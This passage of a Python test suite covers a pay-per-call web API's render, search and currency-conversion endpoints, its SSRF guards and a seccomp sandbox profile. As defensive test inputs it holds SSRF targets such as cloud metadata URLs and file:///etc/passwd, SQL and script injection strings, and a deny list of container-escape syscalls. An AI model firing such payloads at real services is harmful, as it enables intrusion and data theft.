        assert data["title"] == "Rendered Shop"
        assert "# Rendered heading" in data["markdown"]
        assert "Loaded by JavaScript after hydration" in data["markdown"]
        assert data["word_count"] == count_words(data["markdown"])
        assert data["markdown_characters"] == len(data["markdown"])
        assert data["metadata"]["title"] == "Rendered Shop"
        assert data["metadata"]["language"] == "en"
        assert data["metadata"]["canonical_url"] == "https://example.com/shop"
        assert data["metadata"]["open_graph"]["og:title"] == "Rendered OG"
        assert data["metadata"]["json_ld"] == [{"@type": "Product", "name": "Widget"}]
        assert [link["url"] for link in data["metadata"]["external_links"]] == ["https://other.test/x"]
        assert data["structured"] == {"price": "€19.99", "titles": ["Alpha", "Beta"], "missing": None}
        assert data["wait_until"] == "networkidle"
        assert data["render_time_ms"] == 42
        assert response.headers["x-l402-paid-sats"] == "35"
        assert renderer.calls == [("https://example.com/app", selectors)]
        assert app.state.store.total_sats == 35

        # Without selectors structured is null and the renderer gets None.
        plain_payload = {"url": "https://example.com/app"}
        plain = client.post(
            "/v1/render-extract", json=plain_payload,
            headers=auth_headers(request_challenge(client, "/v1/render-extract", plain_payload)),
        )
        assert plain.status_code == 200
        assert plain.json()["structured"] is None
        assert renderer.calls[-1] == ("https://example.com/app", None)


def test_render_extract_validation_ssrf_and_failure_errors(tmp_path: Path) -> None:
    settings = make_settings(tmp_path)
    renderer = FakeRenderer()
    app = make_app(settings, fetcher=FakeFetcher(), auditor=FakeAuditor(), renderer=renderer)
    good = {"url": "https://example.com/app"}
    with TestClient(app) as client:
        # SSRF / URL policy is enforced before a token is spent and before the renderer runs.
        for url, status, code in (
            ("http://127.0.0.1/secret", 403, "ssrf_blocked"),
            ("http://169.254.169.254/latest/meta-data/", 403, "ssrf_blocked"),
            ("http://localhost/", 403, "ssrf_blocked"),
            ("http://[::1]/", 403, "ssrf_blocked"),
            ("file:///etc/passwd", 400, "invalid_url"),
            ("http://example.com:8080/", 403, "ssrf_blocked"),
        ):
            response = client.post("/v1/render-extract", json={"url": url})
            assert response.status_code == status, (url, response.text)
            assert response.json()["error"] == code
        assert renderer.calls == []
        assert db_rows(tmp_path, "SELECT * FROM challenges") == []
        clear_invalid_requests(tmp_path)

        # Selector validation.
        bad_selectors = [
            {"price": "div["},
            {"price": ""},
            {"price": "x" * 201},
            {"price": "div\x00"},
            {"price": 3},
            {"price": []},
            {"price": ["h2", "div["]},
            {f"s{i}": "div" for i in range(21)},
            {"bad key": "div"},
            {"key!": "div"},
            {"": "div"},
            {"price": [f"p{i}" for i in range(21)]},
        ]
        for selectors in bad_selectors:
            response = client.post("/v1/render-extract", json={"url": "https://example.com/app", "selectors": selectors})
            assert response.status_code == 422, (selectors, response.text)
            assert response.json()["error"] == "validation_error"
            clear_invalid_requests(tmp_path)

        challenge = request_challenge(client, "/v1/render-extract", good)
        headers = auth_headers(challenge)
        for selectors in bad_selectors:
            response = client.post("/v1/render-extract", json={"url": "https://example.com/app", "selectors": selectors}, headers=headers)
            assert response.status_code == 422, (selectors, response.text)
            assert response.json()["error"] == "validation_error"
            clear_invalid_requests(tmp_path)
        # The token survived all invalid attempts.
        assert renderer.calls == []

        # Failure modes with fair billing: failed render leaves the token unused.
        for error, status, code in (
            (RenderError("boom"), 502, "render_failed"),
            (RenderUnavailableError("missing"), 502, "render_unavailable"),
            (UpstreamTimeoutError("slow"), 502, "upstream_timeout"),
            (UpstreamTooLargeError("big"), 502, "upstream_too_large"),
        ):
            renderer.error = error
            failed = client.post("/v1/render-extract", json=good, headers=headers)
            assert failed.status_code == status, (error, failed.text)
            assert failed.json()["error"] == code
            assert app.state.store.total_sats == 0
        renderer.error = None
        ok = client.post("/v1/render-extract", json=good, headers=headers)
        assert ok.status_code == 200 and ok.headers["x-l402-paid-sats"] == "35"


def test_web_search_endpoint_and_backends(tmp_path: Path) -> None:
    settings = make_settings(tmp_path)
    fetcher = FakeFetcher(html=DDG_HTML)
    app = make_app(settings, fetcher=fetcher, auditor=FakeAuditor())
    payload = {"query": "bitcoin lightning l402", "max_results": 5}
    with TestClient(app) as client:
        challenge = request_challenge(client, "/v1/web-search", payload)
        assert challenge["price_sats"] == 20
        response = client.post("/v1/web-search", json=payload, headers=auth_headers(challenge))
        assert response.status_code == 200, response.text
        data = response.json()
        assert data["query"] == "bitcoin lightning l402"
        assert data["backend"] == "duckduckgo_html"
        assert data["result_count"] == 3
        assert [item["rank"] for item in data["results"]] == [1, 2, 3]
        assert [item["title"] for item in data["results"]] == ["Alpha Result", "Beta Result", "Gamma"]
        assert [item["url"] for item in data["results"]] == [
            "https://example.com/alpha?x=1",
            "https://example.org/beta",
            "https://example.net/gamma?a=1&b=2",
        ]
        assert data["results"][0]["snippet"] == "Alpha snippet text"
        assert fetcher.calls[0]["url"] == "https://html.duckduckgo.com/html/?q=bitcoin+lightning+l402"
        assert response.headers["x-l402-paid-sats"] == "20"
        assert app.state.store.total_sats == 20

        # Validation with a valid token: every invalid request returns 422 and the token survives.
        valid_payload = {"query": "alpha", "max_results": 1}
        valid_headers = auth_headers(request_challenge(client, "/v1/web-search", valid_payload))
        for bad in (
            {"query": ""},
            {"query": "   "},
            {"query": "x" * 201},
            {"query": "hello\x00world"},
            {"query": "line\nbreak"},
            {"query": "tab\tchar"},
            {"query": "del\x7fchar"},
            {"query": "ok", "max_results": 0},
            {"query": "ok", "max_results": 11},
            {"query": "ok", "max_results": [5]},
            {"query": "ok", "extra": 1},
            {},
        ):
            response = client.post("/v1/web-search", json=bad, headers=valid_headers)
            assert response.status_code == 422, (bad, response.text)
            assert response.json()["error"] == "validation_error"
            clear_invalid_requests(tmp_path)
        limited = client.post("/v1/web-search", json=valid_payload, headers=valid_headers)
        assert limited.status_code == 200, limited.text
        assert limited.json()["result_count"] == 1
        assert limited.json()["results"][0]["rank"] == 1
        assert app.state.store.total_sats == 40

        # Upstream failure is a 502 with fair billing: the token stays unused and can be retried.
        fetcher._html = "<html><body>Service unavailable</body></html>"
        bad_challenge = request_challenge(client, "/v1/web-search", {"query": "hello"})
        failed = client.post("/v1/web-search", json={"query": "hello"}, headers=auth_headers(bad_challenge))
        assert failed.status_code == 502 and failed.json()["error"] == "search_upstream_failed"
        assert app.state.store.total_sats == 40
        fetcher._html = DDG_HTML
        retried = client.post("/v1/web-search", json={"query": "hello"}, headers=auth_headers(bad_challenge))
        assert retried.status_code == 200 and app.state.store.total_sats == 60

    lite_settings = make_settings(tmp_path / "lite", search_backend="duckduckgo_lite")
    lite_fetcher = FakeFetcher(html=DDG_LITE_HTML)
    lite_app = make_app(lite_settings, fetcher=lite_fetcher, auditor=FakeAuditor())
    with TestClient(lite_app) as client:
        lite_payload = {"query": "lite query", "max_results": 5}
        lite = client.post(
            "/v1/web-search", json=lite_payload,
            headers=auth_headers(request_challenge(client, "/v1/web-search", lite_payload)),
        )
        assert lite.status_code == 200, lite.text
        lite_data = lite.json()
        assert lite_data["backend"] == "duckduckgo_lite"
        assert [item["url"] for item in lite_data["results"]] == ["https://lite.example/one", "https://lite.example/three"]
        assert lite_data["results"][0]["snippet"] == "Lite one snippet"
        assert lite_fetcher.calls[0]["url"] == "https://lite.duckduckgo.com/lite/?q=lite+query"


def test_search_falls_back_to_the_other_backend_on_bot_challenge(tmp_path: Path) -> None:
    # The HTML endpoint can answer with a bot challenge (HTTP 202, no result markup).
    # The service must try the other DuckDuckGo endpoint and report the backend it used.
    settings = make_settings(tmp_path)
    calls: list[str] = []

    class ChallengeFetcher(FakeFetcher):
        async def fetch(self, url: str, *, require_html: bool = True) -> FetchedPage:
            calls.append(url)
            if "html.duckduckgo.com" in url:
                page = "<html><body>Unfortunately, bots use DuckDuckGo too. Please complete the following challenge.</body></html>"
                return FetchedPage(
                    requested_url=url,
                    url=url,
                    status_code=202,
                    content_type="text/html",
                    text=page,
                    size_bytes=len(page),
                )
            return FetchedPage(
                requested_url=url,
                url=url,
                status_code=200,
                content_type="text/html",
                text=DDG_LITE_HTML,
                size_bytes=len(DDG_LITE_HTML),
            )

    fetcher = ChallengeFetcher()
    app = make_app(settings, fetcher=fetcher, auditor=FakeAuditor())
    payload = {"query": "l402", "max_results": 3}
    with TestClient(app) as client:
        challenge = request_challenge(client, "/v1/web-search", payload)
        response = client.post("/v1/web-search", json=payload, headers=auth_headers(challenge))
        assert response.status_code == 200, response.text
        data = response.json()
        assert data["backend"] == "duckduckgo_lite"
        assert [item["url"] for item in data["results"]] == ["https://lite.example/one", "https://lite.example/three"]
        assert app.state.store.total_sats == 20
    assert calls == [
        "https://html.duckduckgo.com/html/?q=l402",
        "https://lite.duckduckgo.com/lite/?q=l402",
    ]


def test_default_search_backend_is_auto_and_server_metadata_lists_tools() -> None:
    settings = Settings(_env_file=None, demo_mode=True)
    assert settings.search_backend == "auto"
    server = json.loads((PROJECT_ROOT / "server.json").read_text(encoding="utf-8"))
    assert server["version"] == "1.3.0"
    assert server["websiteUrl"].startswith("https://satsforge.tail55ceab.ts.net")
    assert "web-search" in server["description"] and "render-extract" in server["description"]
    # The MCP Registry schema rejects descriptions longer than 100 characters.
    assert len(server["description"]) <= 100
    assert "# Windows:" not in (PROJECT_ROOT / "README.md").read_text(encoding="utf-8")


def test_dockerfile_prepares_playwright_before_installing_chromium() -> None:
    dockerfile = (PROJECT_ROOT / "Dockerfile").read_text(encoding="utf-8")
    # The runtime stage needs the virtualenv (which holds the playwright package) and
    # libatomic1 (needed by Playwright's bundled Node.js) before installing Chromium.
    copy_venv = dockerfile.index("COPY --from=builder --chown=root:root /opt/venv /opt/venv")
    libatomic = dockerfile.index("apt-get install -y --no-install-recommends libatomic1")
    chromium = dockerfile.index("playwright install --with-deps chromium")
    assert copy_venv < libatomic < chromium


def test_seccomp_profile_is_strict_default_deny_allowlist() -> None:
    profile = json.loads((PROJECT_ROOT / "seccomp-chrome.json").read_text(encoding="utf-8"))
    assert profile["defaultAction"] == "SCMP_ACT_ERRNO"
    assert profile["defaultErrnoRet"] == 1
    arches = {entry["architecture"] for entry in profile["archMap"]}
    assert {"SCMP_ARCH_X86_64", "SCMP_ARCH_AARCH64"} <= arches

    # Docker's includes.arches filter uses Go arch names (amd64, x32, ...). SCMP_ARCH_*
    # strings are silently ignored there, which previously dropped arch_prctl and made
    # glibc abort with "cannot set %fs base address for thread-local storage".
    valid_filter_arches = {"amd64", "x86", "x32", "arm64", "arm"}
    allowed: set[str] = set()
    allowed_all: set[str] = set()
    conditional: dict[str, list[dict[str, Any]]] = {}
    for rule in profile["syscalls"]:
        assert rule["action"] in ("SCMP_ACT_ALLOW", "SCMP_ACT_ERRNO")
        assert rule["names"] and all(isinstance(name, str) and name for name in rule["names"])
        includes = rule.get("includes") or {}
        if "arches" in includes:
            assert includes["arches"], rule
            assert set(includes["arches"]) <= valid_filter_arches, includes["arches"]
            assert not any(str(arch).startswith("SCMP_ARCH_") for arch in includes["arches"])
        if rule["action"] == "SCMP_ACT_ALLOW":
            allowed_all.update(rule["names"])
            if "args" in rule:
                for name in rule["names"]:
                    conditional.setdefault(name, []).append(rule)
            else:
                allowed.update(rule["names"])

    # Debian Bookworm glibc, Python 3.14, Uvicorn, SQLite WAL, Playwright and headless
    # Chromium (chromium_sandbox=True) runtime syscalls on x86_64 and aarch64.
    required = {
        # Thread/process/TLS.
        "arch_prctl", "rseq", "set_tid_address", "set_robust_list", "get_robust_list",
        "gettid", "getpid", "getppid", "getpgid", "setpgid", "getpgrp", "setsid", "getsid",
        "prlimit64", "getrlimit", "setrlimit", "getrusage", "sched_yield", "sched_getaffinity",
        "sched_setaffinity", "sched_getparam", "sched_setparam", "sched_getscheduler",
        "sched_setscheduler", "sched_get_priority_max", "sched_get_priority_min", "uname",
        "sysinfo", "times", "capget", "capset", "prctl",
        # Memory and Chromium IPC/shared memory.
        "brk", "mmap", "mmap2", "munmap", "mprotect", "mremap", "madvise", "mincore",
        "mlock", "munlock", "memfd_create", "membarrier", "shmget", "shmat", "shmdt",
        "shmctl", "futex", "futex_waitv",
        # Filesystem, metadata and polling.
        "open", "openat", "openat2", "creat", "close", "close_range", "read", "write",
        "pread64", "pwrite64", "readv", "writev", "preadv", "pwritev", "lseek", "_llseek",
        "stat", "fstat", "lstat", "newfstatat", "fstatfs", "statfs", "statx", "access",
        "faccessat", "faccessat2", "chmod", "fchmod", "fchmodat", "chown", "fchown",
        "fchownat", "lchown", "umask", "utime", "utimes", "utimensat", "futimesat", "mkdir",
        "mkdirat", "rmdir", "unlink", "unlinkat", "rename", "renameat", "renameat2", "link",
        "linkat", "symlink", "symlinkat", "readlink", "readlinkat", "truncate", "ftruncate",
        "fallocate", "fsync", "fdatasync", "sync", "syncfs", "msync", "flock", "fcntl",
        "ioctl", "dup", "dup2", "dup3", "pipe", "pipe2", "getdents", "getdents64",
        "getcwd", "chdir", "fchdir", "chroot", "splice", "tee", "sendfile", "copy_file_range",
        # Event loops, timers, signals, credentials and sockets.
        "select", "pselect6", "poll", "ppoll", "epoll_create", "epoll_create1", "epoll_ctl",
        "epoll_wait", "epoll_pwait", "epoll_pwait2", "eventfd", "eventfd2", "timerfd_create",
        "timerfd_settime", "timerfd_gettime", "signalfd", "signalfd4", "inotify_init",
        "inotify_init1", "inotify_add_watch", "inotify_rm_watch", "rt_sigaction",
        "rt_sigprocmask", "rt_sigreturn", "rt_sigpending", "rt_sigtimedwait", "rt_sigqueueinfo",
        "rt_sigsuspend", "sigaltstack", "kill", "tgkill", "tkill", "wait4", "waitid", "exit",
        "exit_group", "execve", "execveat", "fork", "vfork", "nanosleep", "clock_nanosleep",
        "clock_gettime", "clock_getres", "gettimeofday", "time", "socket", "socketpair",
        "bind", "listen", "accept", "accept4", "connect", "getsockname", "getpeername",
        "sendto", "recvfrom", "sendmsg", "recvmsg", "sendmmsg", "recvmmsg", "shutdown",
        "setsockopt", "getsockopt", "getuid", "geteuid", "getgid", "getegid", "getresuid",
        "getresgid", "getgroups", "setuid", "setgid", "setresuid", "setresgid", "setgroups",
        "setfsuid", "setfsgid", "getrandom", "seccomp",
    }
    assert required <= allowed_all, sorted(required - allowed_all)

    # arch_prctl must be present with Docker Go arch labels so x86_64 glibc TLS setup works.
    arch_rules = [
        r for r in profile["syscalls"]
        if r["action"] == "SCMP_ACT_ALLOW" and r["names"] == ["arch_prctl"]
    ]
    assert len(arch_rules) == 1
    assert arch_rules[0].get("includes") == {"arches": ["amd64", "x32"]}
    assert "args" not in arch_rules[0]
    for legacy in ("mmap2", "_llseek", "creat"):
        assert legacy in allowed_all, legacy

    # High-risk container-escape and kernel-exploit syscalls must never be allowlisted
    # (neither unconditional nor behind argument constraints).
    high_risk = {
        "ptrace", "bpf", "io_uring_setup", "io_uring_enter", "io_uring_register",
        "userfaultfd", "keyctl", "add_key", "request_key", "perf_event_open",
        "kexec_load", "kexec_file_load", "init_module", "finit_module", "delete_module",
        "mount", "umount", "umount2", "pivot_root", "swapon", "swapoff", "reboot",
        "process_vm_readv", "process_vm_writev", "open_by_handle_at", "name_to_handle_at",
        "acct", "quotactl", "settimeofday", "clock_settime", "adjtimex", "clock_adjtime",
        "syslog", "uselib", "personality", "sethostname", "setdomainname",
        "kcmp", "pidfd_getfd", "process_madvise", "open_tree", "move_mount", "fsopen",
        "fsconfig", "fsmount", "fspick", "mount_setattr",
    }
    assert not high_risk & allowed_all, sorted(high_risk & allowed_all)
    errno_rules = [r for r in profile["syscalls"] if r["action"] == "SCMP_ACT_ERRNO"]
    clone3_rules = [r for r in errno_rules if r["names"] == ["clone3"]]
    assert len(clone3_rules) == 1 and clone3_rules[0]["errnoRet"] == 38
    assert "clone3" not in allowed_all
    # ioctl blocks TIOCSTI (0x5412) and TIOCLINUX (0x541C) with EPERM; other ioctls stay allowed.
    ioctl_errno = [r for r in errno_rules if r["names"] == ["ioctl"]]
    assert len(ioctl_errno) == 2
    assert all(r["errnoRet"] == 1 for r in ioctl_errno)
    assert sorted(int(r["args"][0]["value"]) for r in ioctl_errno) == [0x5412, 0x541C]
    assert all(r["args"][0]["index"] == 1 and r["args"][0]["op"] == "SCMP_CMP_EQ" for r in ioctl_errno)
    assert "ioctl" not in allowed  # no generic ioctl allow: other requests fall through to EPERM
    # prctl is allowlisted only for safe option numbers used by glibc, Python and Chromium.
    assert "prctl" not in allowed
    prctl_rules = conditional.get("prctl", [])
    assert prctl_rules
    prctl_options = set()
    for rule in prctl_rules:
        assert len(rule["args"]) == 1
        arg = rule["args"][0]
        assert arg["index"] == 0 and arg["op"] == "SCMP_CMP_EQ"
        prctl_options.add(int(arg["value"]))
    assert {1, 4, 15, 22, 38, 39, 47} <= prctl_options
    assert 0 not in prctl_options
    for preserved in ("chroot", "fork", "execve"):
        assert preserved in allowed_all, preserved

    # Socket creation is restricted by domain and type: AF_UNIX, AF_INET and AF_INET6
    # only; AF_PACKET (17), AF_NETLINK (16) and raw INET sockets are denied.
    assert "socket" not in allowed
    socket_rules = conditional.get("socket", [])
    assert socket_rules
    socket_domains: set[int] = set()
    for rule in socket_rules:
        args = rule["args"]
        domain_args = [arg for arg in args if arg["index"] == 0]
        assert len(domain_args) == 1 and domain_args[0]["op"] == "SCMP_CMP_EQ"
        domain = int(domain_args[0]["value"])
        socket_domains.add(domain)
        if domain in (2, 10):  # AF_INET, AF_INET6
            type_args = [arg for arg in args if arg["index"] == 1]
            assert len(type_args) == 1
            type_arg = type_args[0]
            assert type_arg["op"] == "SCMP_CMP_MASKED_EQ"
            assert type_arg["value"] == 15  # SOCK_TYPE_MASK
            assert type_arg["valueTwo"] in (1, 2)  # SOCK_STREAM, SOCK_DGRAM only
    assert socket_domains == {1, 2, 10}, sorted(socket_domains)
    assert 17 not in socket_domains and 16 not in socket_domains
    assert "socketpair" not in allowed
    socketpair_rules = conditional.get("socketpair", [])
    assert socketpair_rules
    for rule in socketpair_rules:
        assert len(rule["args"]) == 1
        arg = rule["args"][0]
        assert arg["index"] == 0 and arg["op"] == "SCMP_CMP_EQ" and arg["value"] == 1

    # clone and unshare are allowed only with masked user/PID/net namespace flags;
    # CLONE_NEWTIME (0x80) is part of the mask but never allowed. setns allows only
    # an exact nstype of user, PID or net (never nstype 0).
    ns_mask = 0x7E020080
    user, pid, net = 0x10000000, 0x20000000, 0x40000000
    allowed_combos = {0, user, pid, net, user | pid, user | net, pid | net, user | pid | net}
    for name in ("clone", "unshare"):
        rules = [r for r in profile["syscalls"] if r["action"] == "SCMP_ACT_ALLOW" and r["names"] == [name]]
        assert rules, name
        seen: set[int] = set()
        for rule in rules:
            assert len(rule["args"]) == 1
            arg = rule["args"][0]
            assert arg["index"] == 0 and arg["op"] == "SCMP_CMP_MASKED_EQ"
            assert arg["value"] == ns_mask
            assert arg["valueTwo"] & ~(user | pid | net) == 0
            seen.add(arg["valueTwo"])
        assert seen == allowed_combos, (name, sorted(seen))
    setns_rules = [r for r in profile["syscalls"] if r["action"] == "SCMP_ACT_ALLOW" and r["names"] == ["setns"]]
    assert len(setns_rules) == 3
    seen_nstypes: set[int] = set()
    for rule in setns_rules:
        assert len(rule["args"]) == 1
        arg = rule["args"][0]
        assert arg["index"] == 1 and arg["op"] == "SCMP_CMP_EQ"
        assert arg["value"] in {user, pid, net}
        assert arg["value"] != 0
        seen_nstypes.add(int(arg["value"]))
    assert seen_nstypes == {user, pid, net}


def test_search_html_and_lite_parsers_skip_ads_dedupe_and_drop_unsafe_urls() -> None:
    hits, recognized = parse_html_results(DDG_HTML, 10)
    assert recognized is True
    assert [(hit.rank, hit.url) for hit in hits] == [
        (1, "https://example.com/alpha?x=1"),
        (2, "https://example.org/beta"),
        (3, "https://example.net/gamma?a=1&b=2"),
    ]
    assert all(isinstance(hit, SearchHit) for hit in hits)
    empty, recognized = parse_html_results("<html><body>No results found for your query</body></html>", 5)
    assert recognized is True and empty == []
    _, recognized = parse_html_results("<html><body>unexpected</body></html>", 5)
    assert recognized is False

    lite_hits, lite_recognized = parse_lite_results(DDG_LITE_HTML, 10)
    assert lite_recognized is True
    assert [(hit.rank, hit.title, hit.url, hit.snippet) for hit in lite_hits] == [
        (1, "Lite One", "https://lite.example/one", "Lite one snippet"),
        (2, "Lite Three", "https://lite.example/three", "Lite three snippet"),
    ]
    trimmed, _ = parse_lite_results(DDG_LITE_HTML, 1)
    assert len(trimmed) == 1 and trimmed[0].rank == 1
    _, lite_recognized = parse_lite_results("<html><body>blocked</body></html>", 5)
    assert lite_recognized is False

    for href in (
        "file:///etc/passwd",
        "javascript:alert(1)",
        "mailto:user@example.com",
        "http://127.0.0.1/",
        "http://169.254.169.254/latest/meta-data/",
        "http://192.168.0.1/",
        "http://[::1]/",
        "http://example.com:8080/",
        "https://duckduckgo.com/y.js?ad_domain=ads.test",
        "https://duckduckgo.com/html/?q=no-uddg",
        "//duckduckgo.com/l/?uddg=http%3A%2F%2F10.0.0.1%2F",
        "",
    ):
        assert resolve_result_url(href) is None, href
    assert resolve_result_url("//duckduckgo.com/l/?uddg=https%3A%2F%2Fexample.com%2Fa%3Fb%3D1") == "https://example.com/a?b=1"
    assert resolve_result_url("https://example.com/direct") == "https://example.com/direct"


def test_search_query_is_encoded_and_never_changes_the_target_host(tmp_path: Path) -> None:
    settings = make_settings(tmp_path)
    fetcher = FakeFetcher(html=DDG_HTML)
    app = make_app(settings, fetcher=fetcher, auditor=FakeAuditor())
    tricks = [
        "site:example.com&max_results=10",
        "hello?q=1&url=http://127.0.0.1/",
        "http://169.254.169.254/latest/meta-data/",
        "@evil.example/../../etc/passwd",
        "'; DROP TABLE payments;--",
        "<script>alert(1)</script>",
    ]
    with TestClient(app) as client:
        for query in tricks:
            payload = {"query": query}
            response = client.post(
                "/v1/web-search", json=payload,
                headers=auth_headers(request_challenge(client, "/v1/web-search", payload)),
            )
            assert response.status_code == 200, (query, response.text)
            last_url = fetcher.calls[-1]["url"]
            assert last_url.startswith("https://html.duckduckgo.com/html/?q=")
            assert last_url.count("?") == 1 and last_url.count("&") == 0
            assert "127.0.0.1" not in last_url.split("?", 1)[0]
            assert response.json()["query"] == query


# ---------------------------------------------------------------------------
# EUR converter and milestone
# ---------------------------------------------------------------------------


async def test_eur_converter_kraken_coingecko_cache_fallback_and_errors() -> None:
    state: dict[str, Any] = {"kraken": ("ok", ["76543.21", "0.1"]), "gecko": ("ok", 76000.5), "fail": None}
    calls: list[str] = []

    def handler(request: httpx.Request) -> httpx.Response:
        url = str(request.url)
        calls.append(url)
        if state["fail"] == "network":
            raise httpx.ConnectError("offline")
        if "kraken" in url:
            mode, value = state["kraken"]
            if mode == "error":
                return httpx.Response(500, json={})
            return httpx.Response(200, json={"error": [], "result": {"XXBTZEUR": {"c": value}}})
        mode, value = state["gecko"]
        if mode == "error":
            return httpx.Response(503, json={})
        if mode == "bad-json":
            return httpx.Response(200, text="<html>nope</html>")
        return httpx.Response(200, json={"bitcoin": {"eur": value}})

    clock = [1_000_000.0]
    client = httpx.AsyncClient(transport=httpx.MockTransport(handler))
    try:
        converter = SatsEurConverter(
            70_000.0,
            tickers=(
                ("kraken", "https://api.kraken.com/0/public/Ticker?pair=XBTEUR"),
                ("coingecko", "https://api.coingecko.com/api/v3/simple/price?ids=bitcoin&vs_currencies=eur"),
            ),
            cache_ttl_seconds=900,
            timeout_seconds=1.0,
            client=client,
            clock=lambda: clock[0],
        )
        assert converter.cached_rate == 70_000.0 and converter.source == "fallback"

        first = await converter.refresh()
        assert first.rate == 76_543.21 and first.source == "kraken"
        assert len(calls) == 1 and "kraken" in calls[0]
        assert await converter.get_rate() == 76_543.21
        assert len(calls) == 1  # cached

        clock[0] += 899
        assert await converter.get_rate() == 76_543.21 and len(calls) == 1

        # Cache expired; Kraken fails, CoinGecko answers.
        clock[0] += 2
        state["kraken"] = ("error", None)
        second = await converter.refresh()
        assert second.rate == 76_000.5 and second.source == "coingecko"
        assert len(calls) == 3

        # Both tickers return invalid data: keep the last good rate and back off.
        clock[0] += 901
        state["kraken"] = ("ok", ["not-a-number", "0.1"])
        state["gecko"] = ("ok", -5)
        third = await converter.refresh()
        assert third.rate == 76_000.5 and third.source == "coingecko"
        assert len(calls) == 5
        assert await converter.get_rate() == 76_000.5
        assert len(calls) == 5  # failure is cached for one TTL

        # Network errors and implausible values never corrupt the rate.
        clock[0] += 901
        state["fail"] = "network"
        assert await converter.get_rate() == 76_000.5
        state["fail"] = None
        clock[0] += 901
        state["kraken"] = ("ok", ["1.0", "0.1"])
        state["gecko"] = ("ok", 2_000_000_000.0)
        still = await converter.refresh()
        assert still.rate == 76_000.5 and still.source == "coingecko"

        # A fresh converter with no prior good rate uses the fallback.
        state["kraken"] = ("bad-json", None)
        state["gecko"] = ("error", None)
        fresh = SatsEurConverter(70_000.0, cache_ttl_seconds=900, client=client, clock=lambda: clock[0])
        snapshot = await fresh.refresh()
        assert snapshot.rate == 70_000.0 and snapshot.source == "fallback"
        assert fresh.convert_sats(10) == pytest.approx(0.007)
        assert sats_to_eur(10, 75_000.0) == pytest.approx(0.0075)
        assert sats_to_eur(100_000_000, 76_000.0) == pytest.approx(76_000.0)
        assert sats_to_eur(0, 76_000.0) == 0.0

        offline = SatsEurConverter(75_000.0, tickers=())
        assert await offline.get_rate() == 75_000.0 and offline.source == "fallback"
    finally:
        await client.aclose()

    with pytest.raises(ValueError):
        SatsEurConverter(0.0)
    with pytest.raises(ValueError):
        SatsEurConverter(75_000.0, tickers=(("unknown", "https://example.test"),))


def test_api_uses_injected_converter_live_rate_for_milestone(tmp_path: Path) -> None:
    settings = make_settings(tmp_path, revenue_goal_eur=0.20, rate_limit_requests=1000)
    converter = SatsEurConverter(1_000_000.0, tickers=())
    app = make_app(settings, fetcher=FakeFetcher(), auditor=FakeAuditor(), eur_converter=converter)
    article = {"url": "https://example.com/article"}
    with TestClient(app) as client:
        for path, payload in (
            ("/v1/clean-markdown", article),
            ("/v1/extract-metadata", article),
        ):
            response = client.post(path, json=payload, headers=auth_headers(request_challenge(client, path, payload)))
            assert response.status_code == 200
            assert "x-revenue-milestone" not in response.headers
        crossing = client.post(
            "/v1/dns-ssl-audit", json={"domain": "example.com"},
            headers=auth_headers(request_challenge(client, "/v1/dns-ssl-audit", {"domain": "example.com"})),
        )
        assert crossing.status_code == 200
        assert crossing.headers["x-revenue-milestone"] == "level-1-0.20-eur"
        report = app.state.store.report(btc_eur_rate=converter.cached_rate)
        assert report["total_sats"] == 30 and report["total_eur"] == pytest.approx(0.30)
        assert report["goal_exceeded"] is True

    # Prepaid top-ups are deferred revenue: collected cash alone never crosses the goal.
    settings2 = make_settings(tmp_path / "topup", revenue_goal_eur=1.00, rate_limit_requests=1000)
    converter2 = SatsEurConverter(500_000.0, tickers=())  # 10 sats = EUR 0.05
    app2 = make_app(settings2, fetcher=FakeFetcher(), auditor=FakeAuditor(), eur_converter=converter2)
    with TestClient(app2) as client:
        first = request_challenge(client, "/v1/topup", {"amount_sats": 100})
        r1 = client.post("/v1/topup", json={"amount_sats": 100}, headers=auth_headers(first))
        assert r1.status_code == 200 and "x-revenue-milestone" not in r1.headers
        second = request_challenge(client, "/v1/topup", {"amount_sats": 500})
        r2 = client.post("/v1/topup", json={"amount_sats": 500}, headers=auth_headers(second))
        assert r2.status_code == 200 and "x-revenue-milestone" not in r2.headers
        # 600 sats collected = EUR 3.00, but realized revenue is still EUR 0.00.
        report2 = app2.state.store.report(btc_eur_rate=converter2.cached_rate)
        assert report2["collected_cash_eur"] == pytest.approx(3.00)
        assert report2["realized_revenue_eur"] == 0.0
        assert report2["goal_exceeded"] is False
        assert report2["eur_remaining_to_goal"] == pytest.approx(1.00)

        # Consuming prepaid credit realizes revenue: call 20 hits EUR 1.00 exactly,
        # call 21 crosses the goal and carries the milestone header.
        prepaid_headers = auth_headers(second)
        payload = {"url": "https://example.com/article"}
        for index in range(1, 22):
            spent = client.post("/v1/clean-markdown", json=payload, headers=prepaid_headers)
            assert spent.status_code == 200, spent.text
            if index < 21:
                assert "x-revenue-milestone" not in spent.headers
            else:
                assert spent.headers["x-revenue-milestone"] == "level-1-1.00-eur"
        assert app2.state.store.total_sats == 600
        assert app2.state.store.prepaid_balance(macaroon_payment_id(second)) == 315
        report3 = app2.state.store.report(btc_eur_rate=converter2.cached_rate)
        assert report3["realized_revenue_sats"] == 210
        assert report3["realized_revenue_eur"] == pytest.approx(1.05)
        assert report3["goal_exceeded"] is True
        assert report3["eur_remaining_to_goal"] == 0.0

# ---------------------------------------------------------------------------
# Security: browser SSRF, proxy pinning and sandbox flags
# ---------------------------------------------------------------------------


async def test_browser_request_guard_blocks_ssrf_and_dns_rebinding() -> None:
    table: dict[str, list[str]] = {
        "public.test": ["93.184.216.34"],
        "cdn.test": ["93.184.216.35", "2606:2800:220:1:248:1893:25c8:1946"],
        "rebind.test": ["93.184.216.34"],
        "evil.test": ["127.0.0.1"],
        "meta.test": ["169.254.169.254"],
        "private.test": ["10.0.0.5"],
        "mixed.test": ["93.184.216.34", "192.168.1.1"],
        "v6local.test": ["::1"],
        "empty.test": [],
    }
    guard = BrowserRequestGuard(make_resolver({}, mutable=table))
    assert await guard.check_http_url("https://public.test/app") == (True, "ok")
    assert await guard.check_http_url("http://public.test/img.png") == (True, "ok")
    assert await guard.check_http_url("https://cdn.test/app.js") == (True, "ok")
    assert await guard.check_http_url("https://rebind.test/app") == (True, "ok")

    blocked = {
        "file:///etc/passwd": "blocked_scheme",
        "javascript:alert(1)": "blocked_scheme",
        "data:text/html,<script>alert(1)</script>": "blocked_scheme",
        "blob:https://public.test/abc": "blocked_scheme",
        "ws://public.test/socket": "blocked_scheme",
        "wss://public.test/socket": "blocked_scheme",
        "ftp://public.test/file": "blocked_scheme",
        "http://127.0.0.1/secret": "ssrf_blocked",
        "http://127.1/secret": "ssrf_blocked",
        "http://169.254.169.254/latest/meta-data/": "ssrf_blocked",
